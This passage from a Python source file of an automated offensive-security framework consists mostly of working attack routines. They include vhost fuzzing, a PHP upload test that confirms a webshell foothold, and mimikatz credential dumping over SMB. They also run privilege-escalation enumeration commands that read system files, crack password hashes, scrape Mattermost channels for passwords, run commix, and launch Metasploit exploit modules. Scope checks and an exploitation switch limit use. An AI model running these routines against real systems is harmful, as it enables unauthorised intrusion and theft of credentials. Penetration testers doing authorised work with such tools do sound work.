            "kind": "md5", "username": h["username"], "hash": h["hash"], "host": host, "source": source}, sensitive=True))
    for h in _extract_bcrypt_hashes(text):
        hashes.append(AssetCandidate("hash", f"hash:bcrypt:{h['username'] or '?'}", {
            "kind": "bcrypt", "username": h["username"], "hash": h["hash"], "host": host, "source": source}, sensitive=True))
    return creds, hashes


def vhost_discovery(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = _bare_host(intent.target)
    domain = (intent.payload.get("domain") or "").strip().strip(".")
    out = ctx.artifact_dir(intent)
    if not domain:
        return ToolOutcome(status="failed", summary="vhost_discovery needs a base domain",
                           error="provide the base domain in the payload (e.g. shoppy.htb)",
                           limitations=["no vhost discovery ran"])
    wordlist = _subdomain_wordlist(ctx)
    if wordlist is None:
        return ToolOutcome(status="failed", summary="no subdomain wordlist found",
                           error="install SecLists or add a DNS subdomain wordlist",
                           limitations=["no vhost discovery ran"])
    results_json = out / "ffuf.json"
    cmd = Command(label="vhost_discovery", tool="ffuf",
                  argv=["-u", f"http://{host}/", "-H", f"Host: FUZZ.{domain}",
                        "-w", str(wordlist), "-mc", "all", "-ac",
                        "-t", "20", "-o", str(results_json), "-of", "json", "-s"],
                  targets=[host],
                  timeout=min(ctx.app.config.offensive.timeouts.get("vhost_discovery", 300), 180))
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        return result
    found = _drop_catch_all(_parse_ffuf(ctx.read_text(results_json, 4_000_000)))
    for item in found:
        url = f"http://{item['host']}/"
        result.assets.append(AssetCandidate("endpoint", url, {
            "url": url, "status": item["status"], "size": item["size"],
            "source": "vhost_discovery", "discovered": "vhost", "host_header": item["host"]}))
    result.summary = f"vhost discovery on {domain}: {len(found)} hostname(s) found"
    result.facts.append(IntentFact("web.vhosts",
                                   {"domain": domain, "hosts": [f["host"] for f in found]}, "vhost_discovery"))
    result.artifacts = {"count": len(found), "wordlist": wordlist.name}
    if found:
        result.limitations.append("follow-up probes may need the vhosts added to /etc/hosts or a DNS resolver")
    else:
        result.limitations.append("no additional vhosts found; this does not prove absence")
    return result


def _drop_catch_all(found: list[dict]) -> list[dict]:
    """Drop (status, size) combinations returned for many names (a catch-all/wildcard page)."""
    counts: dict[tuple, int] = {}
    for f in found:
        key = (f.get("status"), f.get("size"))
        counts[key] = counts.get(key, 0) + 1
    threshold = max(3, (len(found) + 9) // 10) if found else 0
    noisy = {k for k, n in counts.items() if n >= threshold}
    return [f for f in found if (f.get("status"), f.get("size")) not in noisy]


def _parse_ffuf(text: str) -> list[dict]:
    try:
        data = json.loads(text)
    except ValueError:
        return []
    found = []
    for r in data.get("results", []):
        host = r.get("host") or (r.get("input") or {}).get("FUZZ")
        if not host:
            continue
        found.append({"host": str(host), "status": r.get("status"), "size": r.get("length")})
    return found


def _subdomain_wordlist(ctx: ToolContext) -> Path | None:
    candidates = [
        Path("/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt"),
        Path("/usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt"),
        Path("/usr/share/seclists/Discovery/DNS/namelist.txt"),
        paths.SHIPPED_CONFIG_DIR / "wordlists" / "subdomains.txt",
    ]
    for path in candidates:
        if path.is_file():
            return path
    return None


def upload_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    field = (intent.payload.get("field") or "file").strip()
    filename = (intent.payload.get("filename") or "aiszx_test.php").strip()
    if not filename.endswith(".php"):
        filename += ".php"
    host = urlparse(url).hostname or url
    cookie = _cookie(ctx, host)
    marker = f"AISZX_UPLOAD_{secrets.token_hex(6)}"
    payload_file = out / filename
    payload_file.write_text(f"<?php echo '{marker}'; ?>", encoding="utf-8")
    upload_out = out / "upload.body"
    argv = ["-sS", "-k", "--max-time", "30", "-F", f"{field}=@{payload_file};filename={filename}",
            "-o", str(upload_out), "-w", "%{http_code}", url]
    if cookie:
        argv += ["-H", f"Cookie: {cookie}"]
    result = ctx.run(Command(label="upload_test", tool="curl", argv=argv, targets=[host],
                             timeout=ctx.app.config.offensive.timeouts.get("upload_test", 120)),
                     out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        return result
    status = _int(ctx.read_text(result.stdout_path, 4_096).strip())
    if status is None or not (200 <= status < 400):
        result.status = "ok"
        result.summary = f"upload test on {url}: upload rejected (HTTP {status})"
        result.limitations.append("the upload endpoint did not accept the file")
        result.artifacts = {"accepted": False}
        return result
    body = ctx.read_text(upload_out, 512_000)
    candidates = [link for link in _extract_links(body, url) if ".php" in link or filename in link]
    if not candidates:
        base = url.rstrip("/")
        for d in ("uploads", "upload", "files", "media", "images"):
            candidates.append(f"{base}/{d}/{filename}")
    executed = False
    reachable = False
    for candidate in candidates[:4]:
        probe = out / "upload.probe"
        argv2 = ["-sS", "-k", "--max-time", "15", "-o", str(probe), candidate]
        if cookie:
            argv2 += ["-H", f"Cookie: {cookie}"]
        probe_result = ctx.run(Command(label="upload_test", tool="curl", argv=argv2, targets=[host],
                                       timeout=ctx.app.config.offensive.timeouts.get("upload_test", 120)),
                               out_dir=out)
        if probe_result.succeeded:
            reachable = True
            if marker in ctx.read_text(probe, 64_000):
                executed = True
                break
    result.status = "ok"
    value = {"type": "unrestricted_file_upload", "url": url, "field": field, "filename": filename,
             "severity": "high", "evidence": f"file uploaded and reachable (executed={executed})"}
    result.assets.append(AssetCandidate("vulnerability", f"upload:{url}:{field}", value))
    if executed:
        result.assets.append(AssetCandidate("foothold", f"foothold:webshell:{url}",
                                            {"vector": "webshell", "url": candidate, "host": host, "confirmed": True},
                                            sensitive=True))
    result.facts.append(IntentFact("upload.tested", value, "upload_test"))
    result.summary = f"upload test on {url}: file {'executed' if executed else 'reachable' if reachable else 'accepted'}"
    result.sensitive = executed
    result.artifacts = {"accepted": True, "reachable": reachable, "executed": executed}
    if not executed:
        result.limitations.append("uploaded file was not confirmed to execute; this does not prove the upload is safe")
    return result


_NT_HASH_RE = re.compile(r"([0-9a-fA-F]{32}):([0-9a-fA-F]{32})")
_EMPTY_NT = "31d6cfe0d16ae931b73c59d7e0c089c0"


def mimikatz_dump(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    password = intent.payload["password"]
    argv = ["smb", host, "-u", intent.payload["username"], "-p", password]
    if intent.payload.get("domain"):
        argv += ["-d", intent.payload["domain"]]
    argv += ["--exec-method", "smbexec", "-M", "mimikatz"]
    result = ctx.run(Command(label="mimikatz_dump", tool="netexec", argv=argv, targets=[host],
                             redact=[password],
                             timeout=ctx.app.config.offensive.timeouts.get("mimikatz_dump", 180)),
                     out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 1_000_000) + "\n" + ctx.read_text(result.stderr_path, 256_000)
    hashes = _extract_nt_hashes(text)
    creds = _extract_cleartext(text)
    result.status = "ok"
    for h in hashes:
        result.assets.append(AssetCandidate("hash", f"hash:nt:{h['username'] or host}",
                                            {"kind": "nt", "username": h["username"], "hash": h["hash"],
                                             "host": host, "source": "mimikatz_dump"}, sensitive=True))
    for c in creds:
        result.assets.append(AssetCandidate("credential", f"credential:dump:{host}:{c['username']}",
                                            {"username": c["username"], "password": c["password"], "host": host,
                                             "source": "mimikatz_dump", "candidate": True, "valid": None},
                                            sensitive=True))
    result.facts.append(IntentFact("mimikatz.dump", {"host": host, "hashes": len(hashes), "cleartext": len(creds)},
                                   "mimikatz_dump"))
    result.summary = f"mimikatz dump on {host}: {len(hashes)} hash(es), {len(creds)} cleartext credential(s)"
    result.sensitive = bool(hashes or creds)
    result.artifacts = {"hashes": len(hashes), "cleartext": len(creds)}
    if not hashes and not creds:
        result.limitations.append("mimikatz produced no extractable hashes or credentials (needs elevated/admin access)")
    return result


def _extract_nt_hashes(text: str) -> list[dict]:
    out = []
    seen: set[str] = set()
    for m in _NT_HASH_RE.finditer(text):
        lm, nt = m.group(1).lower(), m.group(2).lower()
        if nt == _EMPTY_NT:
            continue
        if nt in seen:
            continue
        seen.add(nt)
        window = text[max(0, m.start() - 200):m.start()]
        user = None
        for um in re.finditer(r"(?i)\b(user(?:name)?|account|login)\s*[:=]\s*([A-Za-z0-9._@\\\-]{1,64})", window):
            user = um.group(2)
        out.append({"username": user, "hash": f"{lm}:{nt}"})
    return out


def _extract_cleartext(text: str) -> list[dict]:
    out = []
    seen: set[tuple] = set()
    for m in re.finditer(r"(?i)\b(user(?:name)?|account|login)\s*[:=]\s*([A-Za-z0-9._@\\\-]{1,64})\s*[:=]\s*(\S{1,128})", text):
        key = (m.group(2).lower(), m.group(3))
        if key in seen:
            continue
        seen.add(key)
        out.append({"username": m.group(2), "password": m.group(3)})
    return out


_WIN_PRIVESC_CMD = (
    "whoami /priv & whoami /groups & net localgroup Administrators & "
    "wmic service get name,pathname 2>nul & "
    'reg query "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer" /v AlwaysInstallElevated'
)


def windows_privesc_check(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    password = intent.payload["password"]
    argv = ["smb", host, "-u", intent.payload["username"], "-p", password]
    if intent.payload.get("domain"):
        argv += ["-d", intent.payload["domain"]]
    argv += ["-x", _WIN_PRIVESC_CMD]
    result = ctx.run(Command(label="windows_privesc_check", tool="netexec", argv=argv, targets=[host],
                             redact=[password],
                             timeout=ctx.app.config.offensive.timeouts.get("windows_privesc_check", 180)),
                     out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    flags = _windows_privesc_flags(text)
    result.status = "ok"
    value = {"host": host, "flags": flags, "evidence": _clip(text, 8000)}
    result.facts.append(IntentFact("privesc.windows", value, "windows_privesc_check"))
    result.assets.append(AssetCandidate("privesc", f"privesc:{host}", value, sensitive=True))
    result.summary = f"Windows privesc check on {host}: {len(flags)} candidate(s)"
    result.sensitive = True
    result.artifacts = {"host": host, "candidates": len(flags)}
    if not flags:
        result.limitations.append("no obvious Windows privesc misconfigurations detected; this does not prove absence")
    return result


def _windows_privesc_flags(text: str) -> list[str]:
    flags = []
    lower = text.lower()
    for token, label in (("seimpersonateprivilege", "SeImpersonatePrivilege (token impersonation)"),
                         ("sedebugprivilege", "SeDebugPrivilege"),
                         ("seassignprimarytokenprivilege", "SeAssignPrimaryTokenPrivilege")):
        if token in lower:
            flags.append(label)
    if "alwaysinstallelevated" in lower and "0x1" in lower:
        flags.append("AlwaysInstallElevated enabled")
    if re.search(r"builtin\\administrators", text, re.I):
        flags.append("member of BUILTIN\\Administrators")
    return flags


def _password_wordlists(ctx: ToolContext) -> list[Path]:
    out: list[Path] = []
    configured = ctx.app.config.offensive.bruteforce_wordlist
    if configured:
        p = Path(configured).expanduser()
        if p.is_file():
            out.append(p)
    bundled = paths.SHIPPED_CONFIG_DIR / "wordlists" / "passwords.txt"
    if bundled.is_file():
        out.append(bundled)
    return out


def _read_words(path: Path):
    try:
        for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
            word = line.strip()
            if word and not word.startswith("#"):
                yield word
    except OSError:
        return


def _crack_bcrypt(intent: Intent, ctx: ToolContext, hash_value: str, username: str) -> ToolOutcome:
    out = ctx.artifact_dir(intent)
    hash_file = out / "bcrypt.txt"
    hash_file.write_text(hash_value + "\n", encoding="utf-8")
    pot = out / "john.pot"
    for wordlist in _password_wordlists(ctx):
        argv = ["--wordlist", str(wordlist), "--pot", str(pot), str(hash_file)]
        result = ctx.run(Command(label="hash_crack", tool="john", argv=argv, targets=[],
                                 timeout=ctx.app.config.offensive.timeouts.get("hash_crack", 600)),
                         out_dir=out)
        if result.status == "unavailable":
            return ToolOutcome(status="failed", summary="hash crack: john is not installed",
                               error="install john (`tools install john`) to crack bcrypt hashes",
                               limitations=["no crack ran"])
        if result.status in ("timeout", "cancelled", "scope") or not result.succeeded:
            continue
        show = ctx.run(Command(label="hash_crack", tool="john",
                               argv=["--show", "--pot", str(pot), str(hash_file)],
                               targets=[], timeout=60), out_dir=out)
        if not show.succeeded:
            continue
        text = ctx.read_text(show.stdout_path, 100_000)
        for line in text.splitlines():
            line = line.strip()
            if ":" not in line or "$2" not in line:
                continue
            password = line.split(":", 1)[1].strip()
            if not password:
                continue
            outcome = ToolOutcome(status="ok", summary=f"cracked {username or hash_value[:16]} (bcrypt)",
                                  sensitive=True)
            outcome.assets.append(AssetCandidate("credential", f"credential:cracked:{username or '?'}", {
                "username": username, "password": password, "source": "hash_crack",
                "candidate": False, "valid": None}, sensitive=True))
            outcome.facts.append(IntentFact("hash.cracked", {"hash_type": "bcrypt", "username": username,
                                                              "wordlist": wordlist.name}, "hash_crack"))
            outcome.artifacts = {"cracked": True, "type": "bcrypt", "username": username}
            return outcome
    outcome = ToolOutcome(status="ok", summary=f"hash crack: {username or hash_value[:16]} not in the bundled wordlist")
    outcome.limitations.append("not cracked with the available wordlist(s); try a larger list or hashcat")
    outcome.artifacts = {"cracked": False, "type": "bcrypt"}
    return outcome


def hash_crack(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    hash_value = (intent.payload.get("hash") or "").strip()
    htype = (intent.payload.get("type") or "md5").lower()
    username = intent.payload.get("username") or ""
    if htype == "bcrypt":
        return _crack_bcrypt(intent, ctx, hash_value, username)
    hash_value = hash_value.lower()
    if htype in ("ntlm", "nt"):
        return ToolOutcome(status="ok", summary=f"hash crack: NTLM {hash_value[:24]} needs hashcat",
                           limitations=["NTLM/MD4 cracking is not performed in-process; run `hashcat -m 1000` manually"],
                           artifacts={"cracked": False, "type": "ntlm"})
    algo = {"md5": hashlib.md5, "sha1": hashlib.sha1}.get(htype)
    if algo is None:
        return ToolOutcome(status="failed", summary=f"unsupported hash type {htype}",
                           error=f"hash_crack does not support {htype}", limitations=["no crack ran"])
    for wordlist in _password_wordlists(ctx):
        for word in _read_words(wordlist):
            if algo(word.encode("utf-8")).hexdigest() == hash_value:
                outcome = ToolOutcome(status="ok", summary=f"cracked {username or hash_value[:12]} ({htype})",
                                      sensitive=True)
                outcome.assets.append(AssetCandidate(
                    "credential", f"credential:cracked:{username or hash_value[:12]}",
                    {"username": username, "password": word, "source": "hash_crack",
                     "candidate": False, "valid": None}, sensitive=True))
                outcome.facts.append(IntentFact("hash.cracked",
                                                {"hash_type": htype, "username": username, "wordlist": wordlist.name},
                                                "hash_crack"))
                outcome.artifacts = {"cracked": True, "type": htype, "username": username}
                return outcome
    outcome = ToolOutcome(status="ok", summary=f"hash crack: {username or hash_value[:12]} not in the bundled wordlist")
    outcome.limitations.append("not cracked with the available wordlist(s); try hashcat/crackstation")
    outcome.artifacts = {"cracked": False, "type": htype}
    return outcome


_SSH_PRIVESC_CMDS = ("id; sudo -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null; "
                     "getcap -r / 2>/dev/null; cat /etc/crontab 2>/dev/null")


def ssh_privesc_check(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    username = intent.payload["username"]
    password = intent.payload["password"]
    argv = ["ssh", host, "-u", username, "-p", password, "-x", _SSH_PRIVESC_CMDS]
    result = ctx.run(Command(label="ssh_privesc_check", tool="netexec", argv=argv, targets=[host],
                             redact=[password],
                             timeout=ctx.app.config.offensive.timeouts.get("ssh_privesc_check", 180)),
                     out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    flags = _linux_privesc_flags(text)
    sudo_binaries = _sudo_binaries(text)
    strings_found: dict[str, list[str]] = {}
    for binary in sudo_binaries[:2]:
        argv2 = ["ssh", host, "-u", username, "-p", password, "-x", f"strings -el {binary} 2>/dev/null"]
        r2 = ctx.run(Command(label="ssh_privesc_check", tool="netexec", argv=argv2, targets=[host],
                             redact=[password],
                             timeout=ctx.app.config.offensive.timeouts.get("ssh_privesc_check", 120)),
                     out_dir=out)
        if r2.succeeded:
            strings_found[binary] = _strings_16bit(ctx.read_text(r2.stdout_path, 200_000))
    result.status = "ok"
    value = {"host": host, "flags": flags, "sudo_binaries": sudo_binaries,
             "strings": strings_found, "evidence": _clip(text, 8000)}
    result.facts.append(IntentFact("privesc.linux", value, "ssh_privesc_check"))
    result.assets.append(AssetCandidate("privesc", f"privesc:{host}", value, sensitive=True))
    result.summary = f"SSH privesc check on {host}: {len(flags)} flag(s), {len(sudo_binaries)} sudo binary(ies)"
    result.sensitive = True
    result.artifacts = {"host": host, "candidates": len(flags), "sudo_binaries": len(sudo_binaries)}
    if not flags and not sudo_binaries:
        result.limitations.append("no obvious Linux privesc candidates detected; this does not prove absence")
    return result


def _linux_privesc_flags(text: str) -> list[str]:
    flags = []
    if re.search(r"\(\s*docker\s*\)", text):
        flags.append("member of the docker group")
    if re.search(r"NOPASSWD|\(ALL|may run", text):
        flags.append("sudo rules found")
    if re.search(r"(?m)^/\S+$", text):
        flags.append("SUID/sudo binaries found")
    if re.search(r"cap_\w+", text):
        flags.append("file capabilities found")
    return flags


def _sudo_binaries(text: str) -> list[str]:
    binaries = []
    for m in re.finditer(r"\(([A-Za-z0-9_.\-]+)\)\s*(NOPASSWD:\s*)?(/[\w./\-]+)", text):
        binaries.append(m.group(3))
    return list(dict.fromkeys(binaries))


def _strings_16bit(text: str) -> list[str]:
    found = []
    for line in text.splitlines():
        line = line.strip()
        if 0 < len(line) <= 64 and re.fullmatch(r"[A-Za-z0-9_@./\- ]+", line):
            found.append(line)
    return found[:50]


def _mm_curl(ctx: ToolContext, out: Path, host: str, url: str, path: str, token: str | None,
             filename: str, *, data: str | None = None, timeout: int = 30):
    argv = ["-sS", "-k", "--max-time", "20"]
    if token:
        argv += ["-H", f"Authorization: Bearer {token}"]
    if data is not None:
        argv += ["-X", "POST", "-H", "Content-Type: application/json", "-d", data]
    argv += ["-o", str(out / filename), f"{url}{path}"]
    return ctx.run(Command(label="mattermost_harvest", tool="curl", argv=argv, targets=[host],
                           timeout=timeout), out_dir=out)


def mattermost_harvest(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target.rstrip("/")
    username = intent.payload["username"]
    password = intent.payload["password"]
    out = ctx.artifact_dir(intent)
    host = urlparse(url).hostname or url
    login_body = json.dumps({"login_id": username, "password": password})
    result = _mm_curl(ctx, out, host, url, "/api/v4/users/login", None, "mm-login.json", data=login_body)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    token = None
    if result.succeeded:
        try:
            token = json.loads(ctx.read_text(out / "mm-login.json", 512_000)).get("token")
        except ValueError:
            token = None
    if not token:
        return ToolOutcome(status="ok", summary=f"mattermost harvest: login as {username} failed",
                           limitations=["mattermost login failed; the credential may be wrong"],
                           artifacts={"logged_in": False})
    messages: list[str] = []
    teams = []
    r = _mm_curl(ctx, out, host, url, "/api/v4/teams", token, "mm-teams.json")
    if r.succeeded:
        try:
            teams = json.loads(ctx.read_text(out / "mm-teams.json", 1_000_000))
        except ValueError:
            teams = []
    if not isinstance(teams, list):
        teams = []
    for team in teams[:2]:
        tid = team.get("id") if isinstance(team, dict) else None
        if not tid:
            continue
        r2 = _mm_curl(ctx, out, host, url, f"/api/v4/teams/{tid}/channels", token, f"mm-channels-{tid}.json")
        if not r2.succeeded:
            continue
        try:
            channels = json.loads(ctx.read_text(out / f"mm-channels-{tid}.json", 2_000_000))
        except ValueError:
            channels = []
        if not isinstance(channels, list):
            continue
        for channel in channels[:10]:
            cid = channel.get("id") if isinstance(channel, dict) else None
            if not cid:
                continue
            r3 = _mm_curl(ctx, out, host, url, f"/api/v4/channels/{cid}/posts", token, f"mm-posts-{cid}.json")
            if not r3.succeeded:
                continue
            try:
                posts = json.loads(ctx.read_text(out / f"mm-posts-{cid}.json", 4_000_000))
            except ValueError:
                posts = {}
            for pid in (posts.get("order") or [])[:20]:
                post = (posts.get("posts") or {}).get(pid) or {}
                msg = (post.get("message") or "").strip() if isinstance(post, dict) else ""
                if msg:
                    messages.append(msg)
    creds = _harvest_credentials("\n".join(messages))
    outcome = ToolOutcome(status="ok", summary=f"mattermost harvest on {host}: {len(creds)} credential candidate(s)",
                          sensitive=True)
    for c in creds:
        outcome.assets.append(AssetCandidate("credential", f"credential:harvested:{host}:{c['username']}",
                                             {"username": c["username"], "password": c["password"], "host": host,
                                              "source": "mattermost_harvest", "candidate": True, "valid": None},
                                             sensitive=True))
    outcome.facts.append(IntentFact("mattermost.harvest", {"host": host, "credentials": len(creds)},
                                    "mattermost_harvest"))
    outcome.artifacts = {"logged_in": True, "credentials": len(creds)}
    if not creds:
        outcome.limitations.append("no credential-looking strings found in accessible channels")
    return outcome


def _harvest_credentials(text: str) -> list[dict]:
    creds = []
    seen: set[tuple] = set()
    for m in re.finditer(r"(?i)(user(?:name)?|login)\s*[:=]\s*([A-Za-z0-9._@\-]{1,64})", text):
        user = m.group(2)
        window = text[max(0, m.start() - 120):m.start() + 240]
        pm = re.search(r"(?i)(?:password|passwd|pass)\s*[:=]\s*([^\s,;]{1,128})", window)
        if not pm:
            continue
        key = (user.lower(), pm.group(1))
        if key in seen:
            continue
        seen.add(key)
        creds.append({"username": user, "password": pm.group(1)})
    return creds


def cmd_injection_test(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    out = ctx.artifact_dir(intent)
    argv = ["--url", url, "--batch", "--level=1", "--threads=1", "--output-dir", str(out / "commix")]
    cookie = _cookie(ctx, urlparse(url).hostname)
    if cookie:
        argv += ["--cookie", cookie]
    if intent.payload.get("data"):
        argv += ["--data", intent.payload["data"]]
    cmd = Command(label="cmd_injection_test", tool="commix", argv=argv,
                  targets=[urlparse(url).hostname or url],
                  timeout=ctx.app.config.offensive.timeouts.get("cmd_injection_test", 600))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    vulnerable = bool(re.search(r"is vulnerable to|command injection|OS command injection", text, re.I))
    if vulnerable:
        value = {"type": "cmdi", "url": url, "severity": "high", "evidence": "commix reported command injection"}
        result.assets.append(AssetCandidate("vulnerability", f"cmdi:{url}", value))
        result.facts.append(IntentFact("cmdi.confirmed", value, "cmd_injection_test"))
        result.summary = f"Command injection confirmed on {url}"
    else:
        result.summary = f"no command injection confirmed on {url}"
        result.limitations.append("a bounded commix run cannot prove absence of command injection")
    result.artifacts = {"vulnerable": vulnerable}
    return result


# -- exploitation ------------------------------------------------------------
def _resolve_msf_module(ctx: ToolContext, out, cve: str) -> str | None:
    """Resolve a CVE to a Metasploit exploit module via ``search cve:<id> type:exploit``."""
    cve_id = cve[4:] if cve.startswith("CVE-") else cve
    script = f"search cve:{cve_id} type:exploit; exit -y"
    result = ctx.run(Command(label="exploit_check", tool="msfconsole", argv=["-q", "-n", "-x", script],
                             targets=[], timeout=120), out_dir=out)
    if not result.succeeded:
        return None
    text = ctx.read_text(result.stdout_path, 1_000_000)
    match = re.search(r"\b(exploit/[A-Za-z0-9_/]+)", text)
    return match.group(1) if match else None


def exploit_check(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    module = intent.payload.get("module") or ""
    cve = (intent.payload.get("cve") or "").upper()
    host = intent.target
    out = ctx.artifact_dir(intent)
    if not module and cve:
        module = _resolve_msf_module(ctx, out, cve) or ""
        if not module:
            return ToolOutcome(status="failed",
                               summary=f"no Metasploit exploit module found for {cve}",
                               error=f"`search cve:{cve[4:] if cve.startswith('CVE-') else cve}` returned no exploit "
                                     f"module; add one to offensive.exploit_modules",
                               limitations=["no check ran"])
    if not module or not module.startswith(("exploit/", "auxiliary/")):
        raise IntentError("exploit_check needs a Metasploit module path")
    out = ctx.artifact_dir(intent)
    script = f"use {module}; set RHOSTS {host}; set THREADS 1; check; exit -y"
    cmd = Command(label="exploit_check", tool="msfconsole", argv=["-q", "-n", "-x", script],
                  targets=[host], timeout=ctx.app.config.offensive.timeouts.get("exploit_check", 180))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    vulnerable = bool(re.search(r"appears to be vulnerable|The target is vulnerable|vulnerable", text, re.I)) \
        and not re.search(r"not vulnerable|not exploitable|appears to be safe|check failed", text, re.I)
    safe = bool(re.search(r"not vulnerable|not exploitable|appears to be safe", text, re.I))
    value = {"intent_type": "exploit_check", "module": module, "host": host, "vulnerable": vulnerable,
             "safe": safe, "intent": intent.id,
             "evidence": _clip(text, 2000)}
    result.facts.append(IntentFact("exploit.check", value, "exploit_check"))
    result.facts.append(IntentFact("exploit_check.result", {**value, "intent_type": "exploit_check"}, "exploit_check"))
    result.summary = f"{module} check on {host}: " + ("vulnerable" if vulnerable else "not confirmed")
    result.artifacts = {"vulnerable": vulnerable, "module": module, "host": host}
    return result


def exploit_run(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_exploitation:
        return ToolOutcome(status="failed", summary="exploitation is disabled by configuration",
                           error="offensive.allow_exploitation is false", limitations=["no exploit ran"])
    module = intent.payload.get("module", "")
    command = intent.payload.get("command", "id")
    payload = intent.payload.get("payload", "cmd/unix/generic")
    host = intent.target
    if command not in SAFE_EXEC_COMMANDS:
        raise IntentError(f"exploit_run only permits {', '.join(SAFE_EXEC_COMMANDS)}")
    if not module.startswith("exploit/"):
        raise IntentError("exploit_run needs an exploit/... module")
    out = ctx.artifact_dir(intent)
    script = (f"use {module}; set RHOSTS {host}; set PAYLOAD {payload}; set CMD {command}; "
              "set ExitOnSession false; run; sleep 3; exit -y")
    cmd = Command(label="exploit_run", tool="msfconsole", argv=["-q", "-n", "-x", script],
                  targets=[host], timeout=ctx.app.config.offensive.timeouts.get("exploit_run", 300))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    value = {"intent_type": "exploit_run", "module": module, "host": host, "command": command,
             "session": bool(re.search(r"Command shell session|Meterpreter session|session \\d+ opened", text, re.I)),
             "output": _clip(text, 4000)}
    result.facts.append(IntentFact("exploit.run", value, "exploit_run"))
    result.summary = f"{module} against {host}: command `{command}` sent"
    result.artifacts = {"module": module, "host": host, "command": command}
    return result


# -- credentials and post-exploitation --------------------------------------
def credential_validation(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    protocol = intent.payload.get("protocol", "smb")
    if protocol == "ftp":
        return _credential_ftp(intent, ctx)
    if protocol == "mysql":
        return _credential_mysql(intent, ctx)
    host = intent.target
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    domain = intent.payload.get("domain", "")
    if protocol not in ("smb", "ldap", "winrm", "ssh", "mssql"):
        raise IntentError(f"unsupported credential-validation protocol {protocol!r}")
    if not username or password is None:
        raise IntentError("credential_validation needs a username and password")
    out = ctx.artifact_dir(intent)
    argv = [protocol, host, "-u", username, "-p", password]
    if domain:
        argv += ["-d", domain]
    cmd = Command(label="credential_validation", tool="netexec", argv=argv, targets=[host],
                  redact=[password], timeout=ctx.app.config.offensive.timeouts.get("credential_validation", 120))
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    valid = bool(re.search(r"\[\+\].*(?:Pwn3d!|STATUS_SUCCESS|\(Pwn3d!\)|SMBv\d)", text, re.I)) \
        and not re.search(r"STATUS_LOGON_FAILURE|STATUS_ACCOUNT_|AUTHENTICATION_FAILED", text, re.I)
    admin = bool(re.search(r"Pwn3d!|\(Pwn3d!\)", text, re.I))
    public = {"protocol": protocol, "host": host, "username": username, "domain": domain,
              "valid": valid, "admin": admin, "intent": intent.id}
    result.facts.append(IntentFact("credential.validated", public, "credential_validation"))
    result.assets.append(AssetCandidate(
        "credential", f"credential:{protocol}:{host}:{username}",
        {**public, "password": password}, sensitive=True))
    result.summary = f"{protocol} credentials for {username}@{host}: " + ("valid" if valid else "not accepted")
    result.artifacts = {**public, "password": "***"}
    result.sensitive = True
    return result


def _credential_ftp(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = intent.target
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    out = ctx.artifact_dir(intent)
    cmd = Command(label="ftp_login", tool="curl",
                  argv=["-s", "--connect-timeout", "10", "--max-time", "30",
                        "--user", f"{username}:{password}", "--list-only", f"ftp://{host}/"],
                  targets=[_bare_host(host)], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("credential_validation", 120))
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    valid = result.succeeded and result.exit_code != 67
    public = {"protocol": "ftp", "host": host, "username": username, "domain": "",
              "valid": valid, "admin": False, "intent": intent.id}
    result.status = "ok"
    result.summary = f"ftp credentials for {username}@{host}: " + ("valid" if valid else "not accepted")
    result.facts.append(IntentFact("credential.validated", public, "credential_validation"))
    result.assets.append(AssetCandidate("credential", f"credential:ftp:{host}:{username}",
                                        {**public, "password": password}, sensitive=True))
    result.artifacts = {**public, "password": "***"}
    result.sensitive = True
    return result


def _credential_mysql(intent: Intent, ctx: ToolContext) -> ToolOutcome:
